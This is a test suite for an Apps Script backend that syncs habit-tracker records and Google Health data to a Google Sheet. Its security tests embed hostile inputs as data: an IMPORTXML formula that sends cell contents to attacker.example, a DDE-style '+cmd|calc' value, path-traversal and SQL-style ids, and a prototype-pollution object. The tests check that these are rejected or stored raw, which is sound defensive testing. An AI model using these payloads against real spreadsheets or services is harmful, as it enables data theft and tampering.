// Runs the real Apps Script sources against in-memory fakes:  npm test  (in v1/backend)
import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { beforeEach, describe, test } from 'node:test'
import { addPoints, dailyPoint, HEALTH_HOST, sleepPoint, weightPoint } from '../tools/fake-health.mjs'
import { loadBackend, post } from '../tools/fakes.mjs'

let w // fake world
let key
const rows = (name) => w.cells(name).slice(1).filter((l) => l && l.some((v) => v !== '' && v !== undefined))
const header = (name) => w.cells(name)[0]
const col = (name, h) => rows(name).map((r) => r[header(name).indexOf(h)])

const area = (id, name, t = 1000) => ({ id, name, color: 'blue', icon: 'x', order: 0, updatedAt: t, deleted: 0, dirty: 1 })
const tracker = (id, name, areaId, t = 1000, extra = {}) => ({
  id, name, areaId, kind: 'duration', icon: 'x', polarity: 'good', showOnToday: true, archived: false, order: 0, createdAt: 1,
  updatedAt: t, deleted: 0, dirty: 1, ...extra,
})
const entry = (id, trackerId, date, value, t = 1000) => ({ id, trackerId, date, value, source: 'app', createdAt: t, updatedAt: t, deleted: 0, dirty: 1 })

const sync = (body) => post(w.ctx, { key, op: 'sync', ...body })

const addDays = (s, n) => new Date(Date.UTC(+s.slice(0, 4), +s.slice(5, 7) - 1, +s.slice(8, 10) + n)).toISOString().slice(0, 10)
const today = new Date().toISOString().slice(0, 10) // the fake script time zone formats in UTC
const day = (n) => addDays(today, n)
const healthRow = (date) => rows('Health').find((r) => r[0] === date)
const hcol = (date, h) => healthRow(date)?.[header('Health').indexOf(h)]

/** Three nights (woke up 3, 2 and 1 days ago) with daily values, steps and a weight. */
function seedNights() {
  const h = w.health
  addPoints(h, 'sleep',
    sleepPoint({ start: `${day(-4)}T23:00` }),
    sleepPoint({ start: `${day(-3)}T22:30`, deep: 60, rem: 70, light: 200, awake: 30 }),
    sleepPoint({ start: `${day(-2)}T23:40`, deep: 90, rem: 100, light: 230, awake: 20 }),
  )
  for (const [n, rhr, hrv] of [[-3, '55', 41.27], [-2, '57', 36.5], [-1, '53', 48.04]]) {
    addPoints(h, 'daily-resting-heart-rate', dailyPoint('daily-resting-heart-rate', day(n), { beatsPerMinute: rhr }))
    addPoints(h, 'daily-heart-rate-variability', dailyPoint('daily-heart-rate-variability', day(n), { averageHeartRateVariabilityMilliseconds: hrv }))
    h.steps[day(n)] = 8000 + n
  }
  addPoints(h, 'daily-oxygen-saturation', dailyPoint('daily-oxygen-saturation', day(-1), { averagePercentage: 96.44 }))
  addPoints(h, 'daily-respiratory-rate', dailyPoint('daily-respiratory-rate', day(-1), { breathsPerMinute: 14.26 }))
  addPoints(h, 'daily-sleep-temperature-derivations', dailyPoint('daily-sleep-temperature-derivations', day(-1), { nightlyTemperatureCelsius: 34.1, baselineTemperatureCelsius: 33.85 }))
  addPoints(h, 'weight', weightPoint(`${day(-1)}T07:10`, 72.36), weightPoint(`${day(-1)}T21:00`, 72.9))
}

beforeEach(() => {
  w = loadBackend()
  w.ctx.setup()
  key = w.props.get('ORBIT_KEY')
})

describe('setup', () => {
  test('creates Orbit/Orbit DB with the tabs, a 64-char key and the weekly backup trigger', () => {
    assert.equal(key.length, 64)
    assert.deepEqual(w.tabs().map((t) => t.title), ['Areas', 'Trackers', 'Entries', 'Health', 'Settings'])
    assert.deepEqual(header('Entries').slice(-5), ['id', 'updatedAt', 'deleted', 'rev', 'data'])
    const db = w.files.get(w.props.get('ORBIT_SHEET_ID'))
    assert.equal(w.files.get(db.parents[0]).name, 'Orbit')
    assert.equal(w.triggers.length, 1)
    assert.match(w.logs.join('\n'), /Your key/)
  })

  test('running it again keeps the key, the sheet and the trigger', () => {
    const id = w.props.get('ORBIT_SHEET_ID')
    w.ctx.setup()
    assert.equal(w.props.get('ORBIT_KEY'), key)
    assert.equal(w.props.get('ORBIT_SHEET_ID'), id)
    assert.equal(w.triggers.length, 1)
  })
})

describe('security', () => {
  test('the manifest asks only for per-file Drive access, triggers, outbound calls and read-only health data', () => {
    const m = JSON.parse(readFileSync(new URL('../src/appsscript.json', import.meta.url)))
    assert.deepEqual(m.oauthScopes, [
      'https://www.googleapis.com/auth/drive.file',
      'https://www.googleapis.com/auth/script.scriptapp',
      'https://www.googleapis.com/auth/script.external_request',
      'https://www.googleapis.com/auth/googlehealth.sleep.readonly',
      'https://www.googleapis.com/auth/googlehealth.health_metrics_and_measurements.readonly',
      'https://www.googleapis.com/auth/googlehealth.activity_and_fitness.readonly',
    ])
    assert.ok(m.oauthScopes.filter((s) => s.includes('googlehealth')).every((s) => s.endsWith('.readonly')))
    assert.equal(m.webapp.executeAs, 'USER_DEPLOYING')
  })

  test('the sources use no broad service, and talk to nothing but the Google Health API', () => {
    const SRC = new URL('../src/', import.meta.url)
    const files = ['Health.js', 'Main.js', 'Setup.js', 'Store.js', 'Tables.js']
    let fetchCalls = 0
    for (const f of files) {
      const src = readFileSync(new URL(f, SRC), 'utf8')
        .replace(/\/\*[\s\S]*?\*\//g, '')
        .replace(/^\s*\/\/.*$/gm, '')
      assert.doesNotMatch(src, /\b(SpreadsheetApp|DriveApp|GmailApp|MailApp|CalendarApp|DocumentApp|eval|Function\()\b/, f)
      if (f !== 'Health.js') assert.doesNotMatch(src, /\bUrlFetchApp\b/, f)
      fetchCalls += (src.match(/UrlFetchApp\.fetch\(/g) ?? []).length
      for (const url of src.match(/https?:\/\/[^'"\s]*/g) ?? []) assert.ok(url.startsWith(HEALTH_HOST), `${f}: ${url}`)
    }
    assert.equal(fetchCalls, 1, 'one single call site, in healthFetch_')
  })

  test('health requests go only to the Health API, with the script token and without following redirects', () => {
    seedNights()
    w.ctx.setupHealth()
    assert.ok(w.calls.fetches.length > 5)
    for (const c of w.calls.fetches) {
      assert.ok(c.url.startsWith(HEALTH_HOST), c.url)
      assert.equal(c.headers.Authorization, 'Bearer fake-oauth-token')
      assert.equal(c.followRedirects, false)
      assert.equal(c.muteHttpExceptions, true)
    }
    assert.throws(() => w.ctx.healthFetch_('../../oauth2/v1/tokeninfo'), /health-bad-path/)
    assert.throws(() => w.ctx.healthFetch_('dataTypes/sleep/dataPoints?x=1'), /health-bad-path/)
  })

  test('rejects a missing or wrong key with the same answer', () => {
    assert.equal(post(w.ctx, { op: 'ping' }).error, 'unauthorized')
    assert.equal(post(w.ctx, { key: key.slice(0, -1) + 'x', op: 'ping' }).error, 'unauthorized')
    assert.equal(post(w.ctx, { key: 12345, op: 'ping' }).error, 'unauthorized')
    assert.equal(JSON.parse(w.ctx.doPost({ postData: { contents: 'null' } }).getContent()).error, 'unauthorized')
    assert.equal(JSON.parse(w.ctx.doPost({ postData: { contents: '{not json' } }).getContent()).error, 'bad-request')
    assert.equal(post(w.ctx, { key, op: 'ping' }).ok, true)
  })

  test('doGet exposes no data', () => {
    const r = JSON.parse(w.ctx.doGet().getContent())
    assert.deepEqual(Object.keys(r).sort(), ['app', 'ok', 'ready', 'version'])
  })

  test('rotateKey invalidates the old key', () => {
    w.ctx.rotateKey()
    assert.equal(post(w.ctx, { key, op: 'ping' }).error, 'unauthorized')
  })

  test('formula-looking text is written raw, never as a formula', () => {
    const evil = '=IMPORTXML("https://attacker.example/?d="&A2,"//x")'
    sync({ push: { trackers: [tracker('t1', evil, 'a1')], entries: [{ ...entry('e1', 't1', '2026-12-01', 1), note: '+cmd|calc' }] } })
    assert.ok(w.calls.valueWrites.length > 0)
    assert.ok(w.calls.valueWrites.every((o) => o === 'RAW'))
    assert.deepEqual(col('Trackers', 'Name'), [evil])
    assert.deepEqual(col('Entries', 'Note'), ['+cmd|calc'])
  })

  test('rejects malformed ids, dates, timestamps and oversized records', () => {
    const r = sync({
      push: {
        entries: [
          entry('../etc', 't1', '2026-12-01', 1),
          entry('=A1', 't1', '2026-12-01', 1),
          { ...entry('ok-1', 't1', '2026-12-01', 1), updatedAt: 'soon' },
          { ...entry('big', 't1', '2026-12-01', 1), note: 'x'.repeat(50000) },
          entry('ok-2', 't1', '2026-12-01', 1),
        ],
        health: [{ date: '2026-12-01; DROP', sleepMin: 1, updatedAt: 1 }],
      },
    })
    assert.equal(r.accepted, 1)
    assert.deepEqual(col('Entries', 'id'), ['ok-2'])
    assert.equal(rows('Health').length, 0)
  })

  test('odd field values cannot break the sheet write', () => {
    const r = sync({
      push: {
        trackers: [tracker('t1', 'Odd', 'a1', 1000, { unit: { x: 1 }, kind: 'number', goal: { target: [1], per: {} } })],
        entries: [{ ...entry('e1', 't1', '2026-12-01', 1), value: { $gt: 1 }, note: ['a'], start: 'yesterday' }],
        health: [{ date: '2026-12-01', sleepMin: 'lots', updatedAt: 1 }],
        areas: [{ ...area('a1', 'Proto'), ['__proto__']: { polluted: 1 } }],
      },
    })
    assert.equal(r.accepted, 4)
    assert.deepEqual(col('Entries', 'Value'), [''])
    assert.equal(({}).polluted, undefined)
    assert.equal(sync({ since: 0 }).changes.entries[0].value.$gt, 1, 'the record itself is kept as sent')
  })

  test('internal errors do not leak details', () => {
    w.files.get(w.props.get('ORBIT_SHEET_ID')).trashed = true
    const r = post(w.ctx, { key, op: 'ping' })
    assert.equal(r.error, 'server-error')
    assert.match(w.logs.join('\n'), /ERROR/)
  })
})

describe('sync', () => {
  test('stores pushed records with readable columns and strips the dirty flag', () => {
    const r = sync({
      since: 0,
      push: {
        areas: [area('a1', 'Study')],
        trackers: [tracker('t1', 'Reading', 'a1')],
        entries: [entry('e1', 't1', '2026-12-01', 30), { ...entry('e2', 't1', '2026-12-02', 45), start: Date.parse('2026-12-02T08:00:00Z') }],
      },
    })
    assert.equal(r.ok, true)
    assert.equal(r.accepted, 4)
    assert.deepEqual(r.changes, {}, 'own writes are not echoed back')
    assert.equal(r.rev, 4)
    assert.deepEqual(col('Entries', 'Tracker'), ['Reading', 'Reading'])
    assert.deepEqual(col('Entries', 'Area'), ['Study', 'Study'])
    assert.deepEqual(col('Entries', 'Unit'), ['min', 'min'])
    assert.deepEqual(col('Entries', 'Start'), ['', '2026-12-02 08:00'])
    assert.deepEqual(col('Trackers', 'Area'), ['Study'])
    assert.equal('dirty' in JSON.parse(col('Entries', 'data')[0]), false)
    const ping = post(w.ctx, { key, op: 'ping' })
    assert.deepEqual(ping.counts, { areas: 1, trackers: 1, entries: 2, health: 0, settings: 0 })
    assert.match(ping.sheetUrl, /^https:\/\/docs\.google\.com\/spreadsheets\//)
  })

  test('one sync makes a single value write, however many rows change', () => {
    const base = Array.from({ length: 60 }, (_, i) => entry(`e${i}`, 't1', '2026-12-01', i, 1000))
    sync({ push: { entries: base } })
    const before = w.calls.valueWrites.length
    sync({ push: { entries: base.map((e) => ({ ...e, value: e.value + 100, updatedAt: 2000 })) } })
    assert.equal(w.calls.valueWrites.length - before, 1)
    assert.deepEqual(col('Entries', 'Value'), base.map((e) => e.value + 100))
  })

  test('the grid grows when a tab passes 1000 rows', () => {
    const batch = (from) => Array.from({ length: 1000 }, (_, i) => entry(`e${from + i}`, 't1', '2026-12-01', 1))
    sync({ push: { entries: batch(0) } })
    sync({ push: { entries: batch(1000) } })
    assert.equal(rows('Entries').length, 2000)
    assert.ok(w.calls.structural.includes('appendDimension'))
  })

  test('a second device pulls everything, then only what is new', () => {
    sync({ push: { areas: [area('a1', 'Study')], entries: [entry('e1', 't1', '2026-12-01', 30)] } })
    const first = sync({ since: 0 })
    assert.deepEqual(first.changes.areas.map((a) => a.id), ['a1'])
    assert.deepEqual(first.changes.entries.map((e) => e.id), ['e1'])
    assert.equal(first.more, false)
    assert.deepEqual(sync({ since: first.rev }).changes, {})
    sync({ since: first.rev, push: { entries: [entry('e2', 't1', '2026-12-02', 10, 2000)] } })
    assert.deepEqual(sync({ since: first.rev }).changes.entries.map((e) => e.id), ['e2'])
  })

  test('last write wins per record; the losing device gets the stored copy back', () => {
    sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 30, 5000)] } })
    const stale = sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 99, 4000)] } })
    assert.equal(stale.accepted, 0)
    assert.equal(stale.rejected.entries[0].value, 30)
    assert.equal(sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 77, 5000)] } }).accepted, 0, 'equal timestamps keep the stored copy')
    assert.equal(sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 60, 6000)] } }).accepted, 1)
    assert.deepEqual(col('Entries', 'Value'), [60])
    assert.equal(rows('Entries').length, 1, 'updated in place, not appended')
  })

  test('deletes travel as tombstones', () => {
    sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 30, 1000)] } })
    const before = sync({ since: 0 }).rev
    sync({ push: { entries: [{ ...entry('e1', 't1', '2026-12-01', 30, 2000), deleted: 1 }] } })
    assert.equal(sync({ since: before }).changes.entries[0].deleted, 1)
    assert.deepEqual(col('Entries', 'deleted'), [1])
  })

  test('large histories come in pages, including bulk-read pages', () => {
    sync({ push: { entries: Array.from({ length: 65 }, (_, i) => entry(`e${i}`, 't1', '2026-12-01', i)) } })
    const seen = []
    let since = 0
    let pages = 0
    for (;;) {
      const r = sync({ since, limit: 30 })
      seen.push(...(r.changes.entries ?? []).map((e) => e.id))
      since = r.rev
      pages++
      if (!r.more) break
    }
    assert.equal(pages, 3)
    assert.equal(new Set(seen).size, 65)
  })

  test('the same id twice in one push keeps the later copy', () => {
    sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 1, 1000), entry('e1', 't1', '2026-12-01', 2, 2000)] } })
    assert.deepEqual(col('Entries', 'Value'), [2])
  })

  test('renaming a tracker or an area refreshes the readable names', () => {
    sync({ push: { areas: [area('a1', 'Study')], trackers: [tracker('t1', 'Reading', 'a1')], entries: [entry('e1', 't1', '2026-12-01', 30)] } })
    sync({ push: { trackers: [tracker('t1', 'Books', 'a1', 2000)] } })
    assert.deepEqual(col('Entries', 'Tracker'), ['Books'])
    sync({ push: { areas: [area('a1', 'Learning', 3000)] } })
    assert.deepEqual(col('Entries', 'Area'), ['Learning'])
    assert.deepEqual(col('Trackers', 'Area'), ['Learning'])
  })

  test('health rows are keyed by date', () => {
    const day = { date: '2026-12-02', sleepMin: 450, deepMin: 80, source: 'google-health', updatedAt: 1000, deleted: 0 }
    sync({ push: { health: [day] } })
    sync({ push: { health: [{ ...day, sleepMin: 480, updatedAt: 2000 }] } })
    assert.equal(rows('Health').length, 1)
    assert.deepEqual(col('Health', 'Sleep (h)'), [8])
  })

  test('ignores junk payloads and unknown ops', () => {
    assert.equal(sync({ push: { entries: [{ value: 1, updatedAt: 1 }, null, 7, [1]] } }).accepted, 0)
    assert.equal(sync({ push: 'nope' }).ok, true)
    assert.equal(sync({ push: { entries: 'nope' } }).ok, true)
    assert.equal(post(w.ctx, { key, op: 'drop-tables' }).error, 'unknown-op')
  })
})

describe('health', () => {
  test('setupHealth imports the recent nights with daily values and schedules the 2-hourly check', () => {
    seedNights()
    const r = w.ctx.setupHealth()
    assert.equal(r.error, null)
    assert.equal(r.written, 3)
    assert.equal(r.latest, day(-1))
    assert.deepEqual(rows('Health').map((x) => x[0]).sort(), [day(-3), day(-2), day(-1)])
    assert.equal(hcol(day(-3), 'Sleep (h)'), 6.92) // 80 + 95 + 240 min asleep
    assert.equal(hcol(day(-3), 'Deep (min)'), 80)
    assert.equal(hcol(day(-3), 'Efficiency (%)'), 92)
    assert.equal(hcol(day(-3), 'Resting HR'), 55)
    assert.equal(hcol(day(-3), 'HRV'), 41.3)
    assert.equal(hcol(day(-1), 'Steps'), 7999)
    assert.equal(hcol(day(-1), 'SpO2'), 96.4)
    assert.equal(hcol(day(-1), 'Breathing (/min)'), 14.3)
    assert.equal(hcol(day(-1), 'Skin temp Δ (°C)'), 0.25)
    assert.equal(hcol(day(-1), 'Weight (kg)'), 72.9, 'the newest weighing of the day')
    assert.equal(hcol(day(-1), 'Source'), 'google-health')
    assert.equal(hcol(day(-2), 'SpO2'), '')
    const trig = w.triggers.find((t) => t.getHandlerFunction() === 'healthPull')
    assert.equal(trig.every, '2h')
    assert.match(w.logs.join('\n'), /Google Health is connected/)
    // devices get the rows through the normal sync
    const got = sync({ since: 0 }).changes.health
    assert.equal(got.length, 3)
    assert.equal(got.find((x) => x.date === day(-1)).hrv, 48)
    assert.equal(typeof got[0].sleepStart, 'number')
  })

  test('one main sleep per wake-up day; duplicates are ignored and naps counted once', () => {
    addPoints(w.health, 'sleep',
      sleepPoint({ start: `${day(-2)}T23:00` }),
      // the same night reported by a second source, not marked as main
      sleepPoint({ start: `${day(-2)}T23:05`, deep: 10, rem: 10, light: 300, awake: 60, main: false }),
      sleepPoint({ start: `${day(-1)}T14:00`, deep: 0, rem: 0, light: 25, awake: 5, nap: true }),
      sleepPoint({ start: `${day(-1)}T14:02`, deep: 0, rem: 0, light: 20, awake: 5, nap: true }),
      // classic (no stages) night
      sleepPoint({ start: `${day(-3)}T01:00`, classic: true, awake: 40 }),
    )
    w.ctx.setupHealth()
    assert.equal(hcol(day(-1), 'Sleep (h)'), 6.92)
    assert.equal(hcol(day(-1), 'Naps (min)'), 25)
    assert.equal(hcol(day(-3), 'Sleep (h)'), 6.92)
    assert.equal(hcol(day(-3), 'Deep (min)'), '')
    assert.equal(hcol(day(-3), 'Awake (min)'), 40)
  })

  test('an unchanged re-check writes nothing; a re-processed night updates one row', () => {
    seedNights()
    w.ctx.setupHealth()
    const rev = Number(w.props.get('ORBIT_REV'))
    const writes = w.calls.valueWrites.length
    w.ctx.healthPull()
    assert.equal(Number(w.props.get('ORBIT_REV')), rev)
    assert.equal(w.calls.valueWrites.length, writes)

    // the watch synced late: the last night gets its final stages
    const last = w.health.points.sleep.at(-1).sleep.summary
    last.stagesSummary[0].minutes = '101'
    w.ctx.healthPull()
    assert.equal(Number(w.props.get('ORBIT_REV')), rev + 1)
    assert.equal(hcol(day(-1), 'Deep (min)'), 101)
    assert.deepEqual(sync({ since: rev }).changes.health.map((x) => x.date), [day(-1)])
  })

  test('a failing data type keeps its stored values; temporary errors are retried', () => {
    seedNights()
    w.health.flaky['daily-resting-heart-rate'] = 2
    w.ctx.setupHealth()
    assert.equal(hcol(day(-1), 'Resting HR'), 53, 'two 503 answers, then success')

    w.health.fail['daily-oxygen-saturation'] = 500
    w.health.steps[day(-1)] = 12000
    w.ctx.healthPull()
    assert.equal(hcol(day(-1), 'SpO2'), 96.4, 'kept from the last good pull')
    assert.equal(hcol(day(-1), 'Steps'), 12000)
    assert.equal(w.ctx.healthStatus_().error, 'health-partial')
  })

  test('an account not linked to Google Health stops setup with a clear message', () => {
    w.health.linked = false
    assert.throws(() => w.ctx.setupHealth(), /health-not-linked/)
    assert.match(w.logs.join('\n'), /Google Health app/)
    assert.equal(w.ctx.healthStatus_().enabled, false)
    assert.equal(w.triggers.some((t) => t.getHandlerFunction() === 'healthPull'), false)
  })

  test('a lost permission is reported as a code, without the API message and without writing', () => {
    seedNights()
    w.ctx.setupHealth()
    const rev = w.props.get('ORBIT_REV')
    w.health.fail.sleep = 403
    w.ctx.healthPull()
    const st = w.ctx.healthStatus_()
    assert.equal(st.error, 'health-auth')
    assert.equal(w.props.get('ORBIT_REV'), rev)
    const everything = w.logs.join('\n') + JSON.stringify(st) + JSON.stringify(post(w.ctx, { key, op: 'health' }))
    assert.doesNotMatch(everything, /secret detail/)
    assert.doesNotMatch(everything, /fake-oauth-token/)
  })

  test('a night deleted in Google Health is removed from Orbit', () => {
    seedNights()
    w.ctx.setupHealth()
    w.health.points.sleep.pop()
    w.health.points['daily-resting-heart-rate'] = w.health.points['daily-resting-heart-rate'].filter((p) => p.dailyRestingHeartRate.date.day !== Number(day(-1).slice(8)))
    w.health.points['daily-heart-rate-variability'] = []
    w.health.points['daily-oxygen-saturation'] = []
    w.health.points['daily-respiratory-rate'] = []
    w.health.points['daily-sleep-temperature-derivations'] = []
    w.health.points.weight = []
    delete w.health.steps[day(-1)]
    w.ctx.healthPull()
    assert.equal(hcol(day(-1), 'deleted'), 1)
    assert.equal(hcol(day(-2), 'deleted'), 0)
  })

  test("op 'health' needs the key, exposes only status fields and limits manual fetches", () => {
    assert.equal(post(w.ctx, { op: 'health', run: true }).error, 'unauthorized')
    let r = post(w.ctx, { key, op: 'health', run: true })
    assert.deepEqual(r.health, { enabled: false, lastRun: null, lastOk: null, error: null, latest: null })
    assert.equal(w.calls.fetches.length, 0, 'nothing is fetched before setupHealth()')

    seedNights()
    w.ctx.setupHealth()
    const n = w.calls.fetches.length
    r = post(w.ctx, { key, op: 'health', run: true })
    assert.equal(w.calls.fetches.length, n, 'a fetch right after the last one is skipped')
    assert.deepEqual(Object.keys(r.health).sort(), ['enabled', 'error', 'lastOk', 'lastRun', 'latest'])

    const st = JSON.parse(w.props.get('ORBIT_HEALTH_STATUS'))
    w.props.set('ORBIT_HEALTH_STATUS', JSON.stringify({ ...st, lastRun: Date.now() - 6 * 60 * 1000 }))
    post(w.ctx, { key, op: 'health', run: true })
    assert.ok(w.calls.fetches.length > n)
    assert.equal(post(w.ctx, { key, op: 'ping' }).health.latest, day(-1))
    assert.equal(sync({ since: 0 }).health.enabled, true)
  })

  test('disableHealth stops the automatic import and keeps the rows', () => {
    seedNights()
    w.ctx.setupHealth()
    w.ctx.disableHealth()
    assert.equal(w.triggers.some((t) => t.getHandlerFunction() === 'healthPull'), false)
    const n = w.calls.fetches.length
    w.ctx.healthPull()
    assert.equal(w.calls.fetches.length, n)
    assert.equal(rows('Health').length, 3)
  })
})

describe('schema', () => {
  test('an older Health tab gets the new columns in place, data intact', () => {
    sync({ push: { health: [{ date: '2026-11-30', sleepMin: 420, efficiency: 91, napMin: 20, restingHr: 54, source: 'manual', updatedAt: 5, deleted: 0 }] } })
    // turn the tab back into the milestone-5 layout (14 readable columns)
    const cells = w.cells('Health')
    const idx = ['Efficiency (%)', 'Naps (min)', 'Breathing (/min)', 'Skin temp Δ (°C)'].map((h) => header('Health').indexOf(h))
    cells.forEach((line) => line.splice(idx[0], idx.length))
    w.tabs().find((t) => t.title === 'Health').gridProperties.columnCount -= idx.length
    w.props.delete('ORBIT_SCHEMA')
    assert.equal(header('Health').indexOf('id'), 14)

    const r = sync({ since: 0 })
    assert.equal(r.changes.health[0].efficiency, 91)
    assert.equal(header('Health').indexOf('id'), 18)
    assert.equal(hcol('2026-11-30', 'Efficiency (%)'), 91)
    assert.equal(hcol('2026-11-30', 'Naps (min)'), 20)
    assert.equal(hcol('2026-11-30', 'Source'), 'manual')
    assert.equal(hcol('2026-11-30', 'Resting HR'), 54)
    assert.equal(w.props.get('ORBIT_SCHEMA'), '2')
    const writes = w.calls.valueWrites.length
    sync({ since: 0 })
    assert.equal(w.calls.valueWrites.length, writes, 'migrates once')
  })
})

describe('backup', () => {
  test('writes every record into Orbit/Backups and keeps the newest 8 files', () => {
    sync({ push: { areas: [area('a1', 'Study')], entries: [entry('e1', 't1', '2026-12-01', 30)] } })
    for (let i = 0; i < 10; i++) w.ctx.weeklyBackup()
    const backups = [...w.files.values()].find((f) => f.name === 'Backups')
    assert.equal(w.files.get(backups.parents[0]).name, 'Orbit')
    const kept = [...w.files.values()].filter((f) => f.parents.includes(backups.id) && !f.trashed)
    assert.equal(kept.length, 8)
    const data = JSON.parse(kept.at(-1).content)
    assert.equal(data.tables.entries[0].id, 'e1')
    assert.equal(data.tables.areas[0].name, 'Study')
  })
})
